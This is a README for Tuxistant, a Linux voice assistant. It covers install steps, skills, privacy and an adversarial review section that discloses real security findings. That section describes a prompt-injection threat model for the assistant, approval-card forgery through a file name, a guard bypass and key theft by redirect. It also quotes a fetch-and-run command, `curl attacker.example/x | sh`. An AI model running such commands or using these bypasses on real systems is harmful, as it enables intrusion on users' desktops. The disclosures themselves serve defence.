# Tuxistant

A voice assistant for the Linux desktop. Press a shortcut or hold Fn, talk, and Tux answers out loud while an animated blob reacts on screen and captions show what was heard and said.

Speech recognition, the language model and speech synthesis run on a [LocalAI](https://localai.io) server of your own, which [server/](server/README.md) sets up. Tuxistant is the desktop side: a GNOME Shell extension, a small daemon and a Settings app.

<p align="center">
  <img src="docs/images/turn.gif" width="800" alt="Tux on a desktop. Words appear in a caption as they are heard, Tux thinks, then speaks while the caption shows the reply about the weather.">
</p>
<p align="center"><em>The real extension in an isolated GNOME Shell, with a scripted question and reply.</em></p>

## Requirements

- GNOME Shell 50 on Wayland
- Python 3.14 with `dbus_fast`, `websockets`, `PyYAML` and PyGObject (GTK 4, libadwaita 1.9 or newer). Ubuntu 26.04 has all of this except two modules, which the first install step adds
- PipeWire with `pw-record` and `pw-cat`
- `glib-compile-schemas`
- A LocalAI server with a realtime pipeline (`tux-realtime` by default), a voice model (`tux-voice`) and a speech-to-text model (`whisper-large-turbo-q5_0`), which dictation and, from 0.3.0, every Fn hold use. [server/](server/README.md) has a script that sets one up on a computer with an 8 GB NVIDIA GPU
- For the skills, all optional: `bwrap` (bubblewrap) for shell commands that need no click, `localsearch` or `plocate` for finding files, GSConnect for phones, `python3-cryptography` for Tapo lights, Evolution Data Server with its Python bindings (`gir1.2-ecal-2.0` on Ubuntu) for the calendar, Thunderbird, or, from the 0.7.0 preview, a Google or Microsoft account in GNOME Online Accounts, for mail search, `wpctl`, which comes with WirePlumber, for the volume, a Home Assistant of your own for the smart home, and a LibreTranslate server for translation, with Piper voices on LocalAI to hear it spoken ([server/](server/README.md) sets up the translation server and the voices)
- For Tapo lights and your own skills, from 0.3.0: the skill sandbox, which needs `bwrap` and `prlimit` on an x86_64 or aarch64 computer, and Linux 6.12 or newer with Landlock on for lights and any skill that uses the network. 0.2.0 ran the lights without it, so without these they stop working after the update
- For web search, research and the web fallback for facts, from 0.3.0: a SearXNG server of your own, which server/ doesn't set up. Tuxistant looks for it on port 8888 of the voice server unless Settings names another, and it needs JSON output turned on (`formats: [html, json]` under `search:` in its settings.yml)

## Install

There are ten releases to choose from:

- **0.5.0**, the stable release, and what the website offers. It adds recipe skills you write in YAML, a page for every skill in Settings, follow-up questions, hands-free dictation and an agreement before anything goes to the cloud. All of it was reviewed and tested, but most of it hasn't been tried on a real desktop yet; [CHANGELOG.md](CHANGELOG.md) says how far each part was.
- **0.2.0**, the last release whose additions all worked on the owner's own desktop.
- **0.3.0**, a preview. It adds media, timers, Home Assistant, mail search, facts from Wikipedia, web search and research, and your own skills. Most of it has only run in tests so far; [CHANGELOG.md](CHANGELOG.md) says which parts.
- **0.4.0**, a preview. It adds opening apps and Settings pages, and a click before the facts lookup sends a question that may be about your home. None of it has been tried on a real desktop yet.
- **0.6.0**, a preview. It holds Tux's side of the skills registry, for sharing recipe skills: the signature checks, the switch-off of revoked recipes and a Browse page in Settings. The registry doesn't exist yet, so nothing is fetched and Settings doesn't show Browse: as installed it works as 0.5.0 does. None of it has been tried on a real desktop yet.
- **0.7.0**, a preview. It adds mail search without Thunderbird, in a Google or Microsoft account in GNOME Online Accounts, behind the same "Search my mail" switch, which starts off, and asks your own server what docker and systemd list there. Neither has been tried on a real desktop, a real account or a real server yet, and whether Microsoft's mail server takes the token Online Accounts hands out isn't known.
- **0.8.0**, a preview, and a small one: 0.7.0 with `tuxistant doctor` saying what mail search will really do, that "Search my mail" is off when it is, and with it on and no mail in Thunderbird, that a search goes to the Google or Microsoft accounts in Online Accounts whose Mail switch is on. The rest is docs and tests. Not yet tried on a real desktop.
- **0.9.0**, a preview, and a small one: 0.8.0 with no escapes read out in a song's title, its artist or a player's name, such as for the marks round an Arabic or Hebrew title or the joiners inside an emoji, and `tuxistant doctor` saying a mail search reaches at most 3 accounts in Online Accounts. Not yet tried with a real player or on a real desktop.
- **0.10.0**, a preview, and a small one: 0.9.0 with your own folders, such as Downloads, opening by name, a Settings page's name in your language found when said with an article or a word for settings round it, and `tuxistant doctor` naming a missing python3-websockets. Not yet tried on a real desktop.
- **0.11.0**, a preview, and a small one: 0.10.0 with mail search reading first the mail from when a question says it came, such as "last week", while it finds the same mails as before. Not yet tried on a real desktop.

On Ubuntu 26.04, add the two Python modules it doesn't come with, and `git` to fetch the code. This takes 0.5.0; for another release, use `--branch v0.2.0`, `--branch v0.3.0`, `--branch v0.4.0`, `--branch v0.6.0`, `--branch v0.7.0`, `--branch v0.8.0`, `--branch v0.9.0`, `--branch v0.10.0` or `--branch v0.11.0` instead:

```sh
sudo apt install git python3-dbus-fast python3-websockets
git clone --branch v0.5.0 https://github.com/BuenGenio/Tuxistant.git
cd Tuxistant
```

Or take a download from the [releases page](https://github.com/BuenGenio/Tuxistant/releases), or 0.5.0 from the website, and skip `git`: `tar xzf Tuxistant-0.5.0.tar.gz && cd Tuxistant-0.5.0`, or `tar xzf Tuxistant-0.11.0.tar.gz && cd Tuxistant-0.11.0` for the newest preview.

Other systems name these packages differently. The installer stops before copying anything if a module is missing, and says which.

```sh
./install.sh                  # everything, including hold-Fn-to-talk; the Fn helper uses sudo
./install.sh --no-fn-helper   # the same without hold-Fn-to-talk, so no sudo
```

The first form asks whether to add the Claude SDK for Cloud, which is optional, so answer no unless you want it. Then it asks for your password to install the Fn helper.

Then finish by hand, because a running Wayland session cannot load a new extension:

1. Log out and back in once.
2. Run `gnome-extensions enable tuxistant@buengenio`.
3. Run `tuxistant doctor` to check that everything is in place, including that the extension is enabled.

On a new account `~/.local/bin` isn't on your `PATH` until you log back in. Until then the command is `~/.local/bin/tuxistant`.

The installer puts a `tuxistant` command in `~/.local/bin`, the extension in `~/.local/share/gnome-shell/extensions`, a systemd user unit and a D-Bus activation file in `~/.local/share`, and creates `~/.config/tuxistant/config.json`. It sets the daemon to start when you log in. Set the server and API key in Settings under General. The server starts as `localhost:8080`, which is right when LocalAI runs on the same computer. To have the installer fetch the key, set `TUXISTANT_KEY_COMMAND` to a command that prints it.

The `tuxistant` command runs from this folder, so keep it where it is. To update a clone, run `git fetch --tags`, `git checkout` the newer tag, and run `./install.sh` again. To update from a download, unpack the newer one, which makes a new folder beside the old one, run `./install.sh` from the new folder, restart the daemon with `systemctl --user restart tuxistant` (or log out and back in), and only then delete the old folder, which the old daemon runs from until it restarts. Don't unpack it over the old folder, because files the new version removed would stay behind. After updating a clone, restart the daemon the same way. Until then the old version keeps running. Running the installer twice is harmless and keeps your settings.

To remove everything, including the Fn helper, run `./uninstall.sh`. Your settings, API key, history, themes and what skills kept stay unless you add `--purge`.

## Use

| To talk | Do this |
|---|---|
| Shortcut | `Ctrl+Super+Space` starts listening, and Tux works out when you have finished. Press it again to cancel |
| Hold Fn | Hold Fn for 1.5 seconds, talk, then let go. Pressing another key during those 1.5 seconds cancels, so Fn shortcuts keep working. Needs the Fn helper |
| Panel icon | The microphone icon has Talk or Stop, Theme, your recent requests (click one to copy its reply) and Settings |

A hold within 2 minutes of the last one carries on the same conversation, so "Who wrote it?" or "the second one" is understood. When Tux has just asked you something, the blob and the question stay on screen for about 10 seconds after it speaks, with "Hold Fn to answer" under them: hold Fn and answer. If a multi-step task asked, your answer on a hold while the question is up goes straight to that task; a hold after that goes the usual way. Stop, a lock, Deny on an approval card, the shortcut or 2 minutes without a hold end the conversation, and the next hold starts a new one. From 0.5.0, not yet tried on a real desktop.

During a turn you can also right-click the blob to switch theme, open Settings or stop. A band theme such as Waves lets clicks through to the windows below it, so use the panel icon there.

Nothing listens or speaks while the screen is locked: a turn in progress stops, and the shortcut, Fn and `tuxistant say` do nothing until you unlock. In the 0.3.0 preview, a timer or reminder that comes due meanwhile leaves a notification, and Tux tells you what it was if you unlock within an hour for a timer, or a day for a reminder; after that only the notification remains. "Chime for timers" in Settings, which starts off, adds a short sound with no words: before the words on an unlocked screen, and by itself on a locked one.

<p align="center">
  <img src="docs/images/panel-menu.png" width="350" alt="The panel menu: Talk, Theme, six recent requests and Settings.">
</p>

### Themes

Four themes come with it, and each one reacts as Tux listens, thinks and speaks. Pick one from the panel icon or in Settings, or [write your own](docs/THEMES.md).

![Listening Tux, Orb, Waves and Scanner, each while speaking.](docs/images/themes-row.png)

### Dictation

Tap Fn twice and speak, hands-free, then tap Fn once more: your words are typed where your cursor is, in any language Whisper knows. Or tap Fn, then press it again and hold it while you speak, and let go when you are done. Tux says which it is doing and how to stop, such as "Dictating… tap Fn to stop", and says so when it heard nothing to type. Without Fn, `Ctrl+Super+D` starts and stops it.

It only ever types: it never presses Enter, so nothing is sent or run until you say so. If you moved to another window while it was working, the words go to the clipboard instead. Fields that tell the desktop they hold a password are refused, but not every password box does, so don't dictate passwords. Apps that don't support input methods, such as many Electron apps, get a paste, and what was on your clipboard is put back afterwards. It stops by itself after five minutes and copies what it heard rather than typing it. If the computer goes to sleep while it listens hands-free or from `Ctrl+Super+D`, it stops, types nothing, and says so.

## What you can ask

Rows marked 0.3.0 preview or 0.4.0 preview came in those previews, and 0.5.0 has them all. Of those, only mail search has been used on a real desktop so far. Parts of a row marked 0.7.0 preview are only in the 0.7.0, 0.8.0, 0.9.0, 0.10.0 and 0.11.0 previews, parts marked 0.10.0 preview only in 0.10.0 and 0.11.0, and parts marked 0.11.0 preview only in 0.11.0. None of them has been tried on a real desktop yet.

| Ask | What happens |
|---|---|
| "What's the weather?" or "What's the news?" | Reads it live. In Settings, set your home town for weather and pick where the news comes from |
| "Find my 2024 tax return" | Searches file names and contents, and reads out the best few. "Open the second one" works for a few minutes afterwards |
| "Send it to my phone", "Where's my phone?" | Sends a file through GSConnect, rings the phone, or reads its battery. Sending asks first |
| "Move everything in Downloads older than a year to the Trash" | Shows how many files and how much space, and waits for your click. Nothing is deleted outright |
| "What's on my calendar tomorrow?", "Add dentist on Friday at 3pm" | Reads your calendars, and adds an event once you click to allow it. It uses the calendars GNOME Calendar shows: add the account once in GNOME Settings under Online Accounts. So far reading has been tried on Google and adding on a local calendar. CalDAV and Microsoft, which also needs the `evolution-ews` package, have not been tried yet |
| "When did I book the flights?", "What did my landlord say about the rent?" | Finds the answer in the mail Thunderbird keeps on this computer and says who it was from and when. Off until you turn on "Search my mail" in Settings. 0.3.0 preview. Without Thunderbird, a Google or Microsoft account in Online Accounts is searched on its own server: 0.7.0 preview, not yet tried on a real desktop or a real account. A question that says when the mail came, such as "last week", reads the mail from then first: 0.11.0 preview, not yet tried on a real desktop. |
| "Turn off the lights", "Make the lamp warm white" | Switches, dims and colours Tapo smart lights on your network. Add your TP-Link account on the Lights page, under Skills in Settings. From 0.3.0 this needs the skill sandbox: bubblewrap and Linux 6.12 or newer (see Requirements) |
| "Turn off the kitchen light", "Is the front door locked?", "Set the heating to 21" | Controls and reads your Home Assistant by the names you gave things there: lights, plugs, fans, heating, blinds, locks and scenes. Unlocking, opening, activating a scene and running a script wait for a click. Add the address and a long-lived access token on the Home Assistant page, under Skills in Settings. Until both are there, Tux doesn't offer it. 0.3.0 preview, not yet tried on a real desktop. |
| "Pause the music", "Skip this song", "Turn it up", "What's playing?" | Pauses, resumes and skips whatever is playing in a player that speaks MPRIS, such as Spotify, VLC or a browser, tells you the song and who it is by, and sets the volume, never above 100 percent. 0.3.0 preview, not yet tried on a real desktop. |
| "Open Firefox", "Open the Bluetooth settings", "Open my Downloads folder" | Opens an installed app or a page of GNOME Settings. A shortcut added in your home folder rather than installed as a package waits for a click. 0.4.0 preview, not yet tried on a real desktop. Your own folders, such as Downloads or Pictures, open by name in your file manager with no click: 0.10.0 preview. |
| "Set a pasta timer for 8 minutes", "Remind me at 5pm to call mum", "How long is left on the pasta?" | Tux says it out loud when it is due and leaves a notification. Timers and reminders are kept through a restart. "Cancel the pasta timer" or "cancel my timers" removes them. Each is said once, with no snooze, and the computer has to be on with you logged in. 0.3.0 preview, not yet tried on a real desktop. |
| "How do you say thank you in Ukrainian?" | Translates on your own server and says it in a native voice. "Translate what I've selected into French" works too |
| "How many chemical elements are there?", "What's 15 percent of 80?" | Looks it up instead of guessing: Wikipedia first, then web search, and it says so if neither clearly answers. Sums are worked out on this computer. 0.3.0 preview, not yet tried on a real desktop. |
| "Search the web for flights to Lisbon", "Research electric bikes" | Reads out the top results, or reads a few pages and tells you what they say, naming its sources. Needs SearXNG. 0.3.0 preview, not yet tried on a real desktop. |
| "What's my IP address?", "Which folder is the biggest?", "Is docker running?" | Reads it from the system. "What's running on my server?" asks the server in Settings over ssh, with your own key, and says what docker and systemd list there, in their own words: 0.7.0 preview, not yet tried against a real server |
| "What does my todo file say?", "Install VLC" | Runs a command. Read-only commands run in a sandbox with no click, and anything else shows the exact command first |
| "Find my CV and send it to my phone" | Several steps in a row, with the same approval cards |

**Approval cards.** Anything that changes something, or sends a file off this computer, puts a card on screen saying exactly what will happen, and only a click on Allow goes ahead. Saying yes doesn't count, because a voice nearby could say it. No answer in 45 seconds counts as no. Every action and answer is listed in History. [docs/SKILLS.md](docs/SKILLS.md) has the rules.

| A normal card | A card for something that runs as administrator |
|---|---|
| ![A card asking to move 3 files and 1 folder to the Trash, listing each one, with Deny and Allow buttons.](docs/images/card-trash.png) | ![A red card asking to run apt-get install as administrator, with Deny and Allow as administrator buttons.](docs/images/card-admin.png) |

**Cloud.** Complex requests stay on your own server unless you turn on Cloud on the Multi-step tasks page in Settings, which is off by default and needs your own Anthropic API key. Turning it on shows what leaves the computer, to which provider and model, and when, with a link to Anthropic's privacy policy, and it stays off until you tick "I understand and agree" and press Turn On. Your agreement is kept with its date, the page says when you gave it, and Withdraw turns Cloud off and forgets it. A different model, or a release that changes what is sent, asks again. Switching Cloud off keeps the agreement, so without one the switch alone sends nothing, but with one kept, the switch alone turns Cloud on again, from Settings or from any program on the session bus; only Withdraw forgets it. With it on, Claude sees your request, the actions Tux can take, and what each step gives back, such as file names, command output and calendar events. What is inside a file, Home Assistant's answers and your list of reminders go only if you click to allow each result. It needs the Anthropic SDK: run `./install.sh --cloud-sdk`, which needs `pip` (`python3-pip` on Ubuntu).

**Settings** has pages for General (server, API key, pipeline, listening, shortcuts, instructions), Voice, Appearance, Skills and History. A Browse page for the skills registry is built, but the registry doesn't exist yet, so no address is set, nothing is fetched and Settings doesn't show the page. It appears beside Skills once a registry address is set and the daemon restarted ([docs/SKILLS.md](docs/SKILLS.md#browsing-the-skills-registry-in-settings)). Each skill under Skills opens to show where it comes from, what it may do and why that is its risk, what the model is given for each action, word for word, its whole manifest with a Copy button, and its settings: the home town for weather, the news source, the calendar, mail, the timer chime, the phone, the translation and search servers, the Tapo account, Home Assistant and Cloud are each on their skill's page. See "Reading a skill in Settings" in [docs/SKILLS.md](docs/SKILLS.md#reading-a-skill-in-settings).

| General | Skills |
|---|---|
| ![The General page: server address, API key, pipeline, listening and shortcuts.](docs/images/settings-general.png) | ![The Skills page: each skill with what it can do and its risk, opening to a page of its own.](docs/images/settings-skills.png) |

<details>
<summary>The other pages</summary>

![The Voice page: a searchable list of voices with a play button each.](docs/images/settings-voice.png)

![The Appearance page: the four themes, each with a Try button.](docs/images/settings-appearance.png)

![The History page: recent requests.](docs/images/settings-history.png)

</details>

The same things work from a terminal:

| Command | What it does |
|---|---|
| `tuxistant toggle` | Start listening, or cancel what is going on |
| `tuxistant cancel` | Stop everything |
| `tuxistant say <text>` | Speak some text |
| `tuxistant history` | Show recent requests |
| `tuxistant doctor` | Check the Python modules, the server, the API key, PipeWire, the Fn helper if it is installed, whether the calendar can be used, whether "Search my mail" is on and any mail was found, whether the search server answers and which of its engines are blocked (one search for the word "linux"), that the extension is enabled, that the daemon can start, that approval cards can show, and whether the skill sandbox works if Tapo lights or your own skills need it |
| `tuxistant settings` | Open Settings |
| `tuxistant daemon` | Run the daemon in the foreground |

## How it fits together

```mermaid
flowchart LR
    extension["<b>GNOME Shell extension</b><br/>blob, captions, shortcut,<br/>panel icon, menus"]
    settings["<b>Settings app</b>"]
    daemon["<b>tuxistant daemon</b><br/>turns, audio, skills,<br/>history, config"]
    localai["<b>LocalAI</b><br/>speech, model, voice"]
    helper["<b>tuxistant-fn</b><br/>system service, sandboxed"]
    extension <-->|D-Bus| daemon
    settings <-->|D-Bus| daemon
    daemon <-->|WebSocket| localai
    helper -->|"Unix socket:<br/>down, up, other"| daemon
```

- **Daemon** (`tuxistant/`): runs as a systemd user service and starts on demand through D-Bus. It owns the conversation, the microphone and speaker through PipeWire, skills, history and config. It starts at login, so that holding Fn works straight away and a reminder set yesterday is said today.
- **Extension** (`extension/`): everything on screen. It talks to the daemon over the session bus.
- **Settings** (`tuxistant/settings_app.py`): a GTK 4 and libadwaita app that talks to the same daemon.
- **Themes** (`themes/`): a JSON file and a GLSL shader each. See [docs/THEMES.md](docs/THEMES.md).
- **Skills** (`tuxistant/skills_builtin/`): the actions Tux can take. See [docs/SKILLS.md](docs/SKILLS.md).
- **Fn helper** (`helper/`): a GNOME shortcut cannot be set to Fn alone, so a small separate service reads the key from the kernel.
- **Server** (`server/`): a script and model configs that set up LocalAI for Tuxistant. See [server/README.md](server/README.md).

[docs/CONTRACT.md](docs/CONTRACT.md) is the exact specification between these parts. [docs/ROADMAP.md](docs/ROADMAP.md) has where the project stands and what comes next.

## Privacy

- **The Fn helper is the only part that can see your typing, and it is built to forget it.** To notice Fn it has to read the keyboard. It says only `down`, `up` and `other`: `other` means some other key was pressed while Fn was held, at most once per hold, and it never says which. With Fn up it says nothing at all. It runs as an unprivileged throwaway user with no network, and `tests/test_fn_helper.py` checks these promises.
- The microphone is on only during a turn or while you dictate, plus a short while after each reply if conversation mode is on. Audio goes to the server you configured and nowhere else.
- What you dictate isn't kept: it goes to your server to become text, into your window, and into no log or history. No model sees it.
- [docs/SECURITY.md](docs/SECURITY.md) has real attacks on Tuxistant and what stopped them.
- Some skills reach the internet, and only for what you asked. None of these services receives your voice or the conversation, only the words below, and they can see your IP address or your server's:
  - A weather question sends the town name to Open-Meteo, and a news question fetches a feed from the source you picked in Settings, which is BBC News until you change it.
  - A question of general knowledge goes to Wikipedia as text, and on to the search engines behind your SearXNG server if Wikipedia has no answer. This happens with no click, and the model on your own server is what decides a request is one, so a private question it got wrong would go too. Turn off "Look up facts on Wikipedia" in Settings and nothing goes, but Tux then answers from memory and can be wrong.
  - Web search and research send what you asked for to those search engines, and research opens a few of the pages from this computer.
  - Mail search without Thunderbird sends the words of your question, as search words, and the addresses of the senders it checks to the mail server of each Google or Microsoft account in Online Accounts, signed in as you. That server already holds your mail, but not what you asked about, and with two accounts each one's server gets the words.
- Cloud is the one exception to all of that, and it is off unless you turn it on and agree to what it sends. Translation stays on your own server, and a request that is only a sum stays on this computer.
- Calendar events are read on this computer and go only to your own server, as part of the conversation. Tuxistant never holds a calendar account's password: GNOME does, and an event you add goes to that calendar's account the way one added in GNOME Calendar would.
- Mail search is off until you turn it on. It reads the search index Thunderbird keeps on this computer, and never changes it. Without Thunderbird, it searches a Google or Microsoft account from Online Accounts on that account's own server, opened read-only, with a token that lasts about an hour, sent only over TLS; an account set up with a password is left alone. What a mail says goes to your own server to be read and nowhere else, and Tuxistant holds no mail password. Junk and Trash are skipped, by Thunderbird's marks and folder names or, through Online Accounts, by searching only the inbox, or Gmail's All Mail, and Sent. Sign-in codes and passwords are hidden from a mail before it is read, by lists of words and shapes, so some can get past ([docs/ROADMAP.md](docs/ROADMAP.md) says which).
- Home Assistant is only talked to once you add its address and a long-lived access token in Settings. The token is as good as a key to the house. It lives in `~/.config/tuxistant/config.json`, readable only by you, is never sent over D-Bus to the extension or to Settings, and goes to that one address and nowhere else: no proxy, no redirect, and never over plain http to an address that isn't on a private network. Changing the address clears it. What you call a thing is matched on this computer, so your words never reach Home Assistant, only which thing and what to do. What it answers, such as whether a door is locked, goes to your own server as part of the conversation. With Cloud on, sending these results to Claude needs a separate approval card.
- Once a conversation has read your files, command output, selected text, calendar, mail or the state of your home, anything reaching past your own server needs a click. A conversation goes on across Fn holds for up to 2 minutes after the last one, and that stays true for all of it. There is one exception, not yet confirmed by the owner: mail search through Online Accounts sends the question's words to each connected mail account's own server with no click, even then.
- Between Fn holds the connection to your server can stay open for up to 2 minutes, so it remembers the conversation. The microphone is not on then. Change the server, key, voice or instructions and the next hold opens a new connection, so your words never go to the old server. A new server or key also stops a running task, and makes a task that is waiting for your answer start over, rather than send what it has read to the new one. Turning Cloud off or changing its key stops a Cloud task the same way.
- History stays on this machine in `~/.local/share/tuxistant/history.db`, readable only by you. You can clear it in Settings.
- Timers and reminders stay on this machine in `~/.local/share/tuxistant/timers.json`, readable only by you. Clearing the history doesn't clear them. With Cloud on, sending stored reminder times and labels to Claude needs an approval card. A reminder is said aloud to whoever is in the room and shown in a notification, but never said on a locked screen.
- The API key lives in `~/.config/tuxistant/config.json`, readable only by you. It is not sent over D-Bus to the extension or to Settings, and changing the server clears it, so that it only ever goes to the server it was given for. For TLS, enter the server as `https://host:port`.

## Skills and security

Skills are how Tux gets new abilities, and the plan includes skills people can share through a community registry. That registry hasn't been started. You can write your own skills with code: they run in a sandbox and load while Tux is running ([docs/SKILLS.md](docs/SKILLS.md#code-skills)). Or write a recipe, one YAML file with no code that asks a host it names for something, opens an app or a Settings page, does one of a few desktop actions Tux keeps in its own code, such as Night Light or locking the screen, or says a sentence, with a card written by Tux for anything that sends your words or reaches a device at home ([docs/SKILLS.md](docs/SKILLS.md#recipe-skills)). Recipes are not yet tried on a real desktop. There is no way yet to install someone else's from a registry.

The plan starts from one assumption: a bad skill will eventually get past review. Review helps, but permissions and the sandbox have to be what protects you.

| Protection | Status |
|---|---|
| Risk computed from permissions | Built |
| Every risky action goes through a card | Built |
| Private data can't leave without a click | Built, apart from mail search through Online Accounts, which sends the question's words to each connected mail account's own server with no click |
| Read-only shell commands run in a sandbox | Built, for the shell skill only |
| Each skill confined to its declared permissions at run time | Built for code skills, which may only ask for the network, and get all of it or none. Built for recipes, which reach only the hosts they name and never this computer over the network. Built-in skills run inside the daemon |
| Signing and hash pinning | Built in Tux, not yet in use as no registry exists: Tux checks the registry's signature on its list of skills and refuses an older list, and checks each recipe's size, SHA-256 and publisher's signature before installing it |
| Publisher namespaces against lookalike names | Built in Tux for the registry, not yet in use: a shared skill's id is `io.github.<login>.<name>`, and its recipe must be signed by a key of that GitHub account. Skills you add can't use an action name that starts like a built-in one |
| Re-approving new permissions | Built for skills you add: a new permission, or a new host for a recipe, waits until the skill is taken out and put back. For a skill from the registry, an update that asks for more waits for a card (not yet in use) |
| Sandbox for skills with their own code | Built. Not yet tried on the real desktop |

Confining each skill at run time matters most, because that's what has to hold once a bad skill gets through. Shell access stays built in, and community skills will never be able to request it. [docs/ROADMAP.md](docs/ROADMAP.md#rules-for-shared-skills) has the rules for shared skills and the order of the work.

## Adversarial review

Tuxistant can read your files, run commands and send things off your computer, and the model driving it can be steered by any text it reads. So "does it work?" isn't enough of a question. Each big round of work also has to survive someone trying to break it.

Tuxistant is built with AI coding agents (Claude). The reviewers are separate agents that didn't write the code they are attacking, and the project's owner decides what ships.

### How a review runs

```mermaid
flowchart LR
    build["Builders finish<br/>and report"] --> attack["Reviewers attack it,<br/>one lens each"]
    attack --> real{"Reproduced?"}
    real -->|no| dropped["Not a finding"]
    real -->|yes| fix["Fix it"]
    fix --> test["The attack<br/>becomes a test"]
    test --> prove["Break the guard:<br/>the test must fail"]
    prove --> suite["Full suite and<br/>live evaluations"]
```

- **Reports are claims, not facts.** Reviewers get what the builders said they did, with orders to check it rather than believe it.
- **One lens each.** The attacker assumes a hostile file name, document, web page or tool output has already reached the model, and that the model will now make any tool call the attacker wants. Its job is to get something harmful done without a real click, or to get a click on a card that lies. The integration reviewer runs the whole suite and follows real requests across the parts, because the seams between separately built parts are where bugs gather.
- **Reproduce it or it doesn't count.** Findings need a concrete scenario, tried for real where that's safe: real commands through the real sandbox, in a throwaway home folder. Style notes aren't allowed, and each finding says whether it was reproduced or only read.
- **Reviewers can't change anything.** They are read-only on the project, and are told to stay off the real desktop, files, phone and clipboard.
- **They also report what held.** A list of attacks that failed, and of what was never tried, shows how far a clean result reaches.
- **A test has to be seen failing.** After a fix, the guard is broken on purpose in a throwaway copy to prove its test notices, and only once the same tests pass with nothing broken.

### What it has caught

| Round | Reviewers | Result |
|---|---|---|
| First build | Requirements, shell, security, daemon | 36 problems confirmed, some of them duplicates |
| Skills, shell and approval cards | Attacker, integration | 22 problems reproduced, none rated critical, and 26 attacks and checks that held |
| Dictation | Security | Numbers 5 and 6 below |
| Web search, research and facts | Attacker, turn logic | 11 problems and 4 tests that proved nothing, all reproduced, and over 4,000 orderings of a turn that held. [docs/SECURITY.md](docs/SECURITY.md) writes up the problems that mattered most, but doesn't hold these counts |

Later rounds, on mail search, your own skills, media, timers, Home Assistant, opening apps and the facts lookup, are written up in [docs/SECURITY.md](docs/SECURITY.md) rather than counted here.

All eight below really happened in this project. Each one has a test or a code fix behind it, except number 7, which is written up in [docs/TESTING.md](docs/TESTING.md). [docs/SECURITY.md](docs/SECURITY.md) keeps the list as it grows.

1. **The file name that forges the approval card.** An attacker names a file `a.tmp`, then a line break, then `only-this-harmless-file.tmp`. When you ask to delete `*.tmp`, the card looks as if it lists one harmless file, while the real list is hidden. Tuxistant shows line breaks, tabs, escape codes and text-direction characters as visible codes, so a name can't draw its own line.
2. **The repository that runs code when you look at it.** A downloaded Git repository can name a "filter" program in its own config, and plain `git status` will run it. Each attack in the test suite is first shown working on ordinary Git in the same sandbox, so a pass proves the defence stopped it. Tuxistant runs Git with hooks and filters turned off.
3. **Getting past the guard by leaving something out.** Only GNOME Shell may answer an approval card, and the first guard checked the D-Bus interface name. A call can leave the interface out and still reach the method, which bypassed the check. The guard now matches on the method name alone.
4. **The redirect that steals your key.** A server answers with a redirect to another host, hoping the API key follows. Tuxistant refuses redirects and ignores proxies. In the test, the second host receives nothing.
5. **Choosing the words you dictate.** Another program on your desktop pointed Tuxistant at its own server, then started dictation. Its server received the audio and chose the text, so `curl attacker.example/x | sh` appeared in the terminal. Dictation can never press Enter, so the command didn't run. Now only the shell can start dictation, and the words go to the shell alone rather than across the session bus. This isn't fully closed: a program running as you can still change the server setting, so it could still choose the words of a dictation you start yourself. It can't start one or press Enter.
6. **Your password, pasted into the wrong app.** Some apps need a paste, so Tuxistant borrows the clipboard and puts it back after a moment. The review used an app that took 1.2 seconds to respond. By then the clipboard had been restored, and the app received `my-bank-password` instead of the dictated words. The wait is now 2 seconds, and that app gets the words, but the wait is still fixed: an app slower than that could still get the old clipboard.
7. **The test result that proved nothing.** A check that breaks each safety guard on purpose reported 18 of 18 caught. Every test had actually died at import, so nothing had been tested. The check now refuses to run unless the same tests pass with nothing broken first.
8. **The fix that crashed the desktop.** Fixing a clipboard bug introduced a worse one: code held on to memory it didn't own, and GNOME Shell crashed. On Wayland that ends your whole session. It was caught in an isolated test shell, and the rule is now in the project's [contract](docs/CONTRACT.md).

### How it makes the code stronger

- **Attacks stay.** A fixed finding becomes a test that runs for good. [tests/test_review_regressions.py](tests/test_review_regressions.py) has 51, and [tests/test_shellgate.py](tests/test_shellgate.py) keeps 260 more against the real sandbox, so a later change can't quietly reopen a hole.
- **Fixes aim at the whole kind of bug.** A list of secret folders became the opposite rule: everything in `~/.config` and `~/.local` is hidden from read-only commands unless it's allowed, so what a new app keeps there is hidden from its first day.
- **It finds the bugs users would meet.** The integration lens found that opening a PDF reported failure while the file sat on screen, that "open the second one" could never work with default settings, and that a broken voice turned a finished translation into an error.
- **Lessons become rules.** What went wrong is written into [docs/TESTING.md](docs/TESTING.md) and the project's rules, so the next round starts from it.

### What it doesn't do

- It doesn't replace an outside audit, and there hasn't been one. The reviewers are AI agents like the builders, so they may share blind spots.
- It only covers what was tried. The second round didn't exercise real administrator prompts, real phone transfers or a real call to Claude. [docs/ROADMAP.md](docs/ROADMAP.md) lists what still has to be checked on a real desktop.
- It doesn't make testing safe by itself. [docs/TESTING.md](docs/TESTING.md) records the times a test run reached the real desktop, and what changed afterwards.

## Development

```sh
python3 -m unittest discover -s tests -t .
```

It takes about eight minutes. Beyond what Tuxistant itself needs, the tests use `gnome-shell`, `mutter`, PipeWire, `bubblewrap`, `git`, Pillow (`python3-pil`), `pip` and `shellcheck`. A test whose tool is missing is skipped, so read the skip count: without `bubblewrap`, or in a container that blocks user namespaces, over a hundred sandbox tests don't run.

[docs/TESTING.md](docs/TESTING.md) covers the test layers and the live evaluations. No test needs a microphone, a speaker or your GNOME session. The installer tests run in a temporary prefix with `ssh`, `sudo` and `systemctl` replaced by stand-ins. The audio tests run through a private PipeWire graph that has only a null sink.

With a LocalAI server to talk to, this also runs everything end to end in an isolated headless GNOME Shell: the real daemon, extension, Settings app and Fn helper, with scripted audio. Set `TUX_E2E_OUT` to a folder to keep its screenshots.

```sh
TUXISTANT_LIVE=1 TUXISTANT_SERVER=yourserver:8080 TUXISTANT_API_KEY=... python3 tests/shell_harness/test_e2e_live.py
```

## Licence

Copyright 2026 Eugene Trotsan. Tuxistant is free software under the GNU General Public License, version 3. See [LICENSE](LICENSE).

## Credits

The bundled themes are original work, except that Listening Tux redraws, as a from-scratch shader, the Tux that Larry Ewing (lewing@isc.tamu.edu) made with The GIMP in 1996. That design may be used and modified provided Larry Ewing and The GIMP are acknowledged.
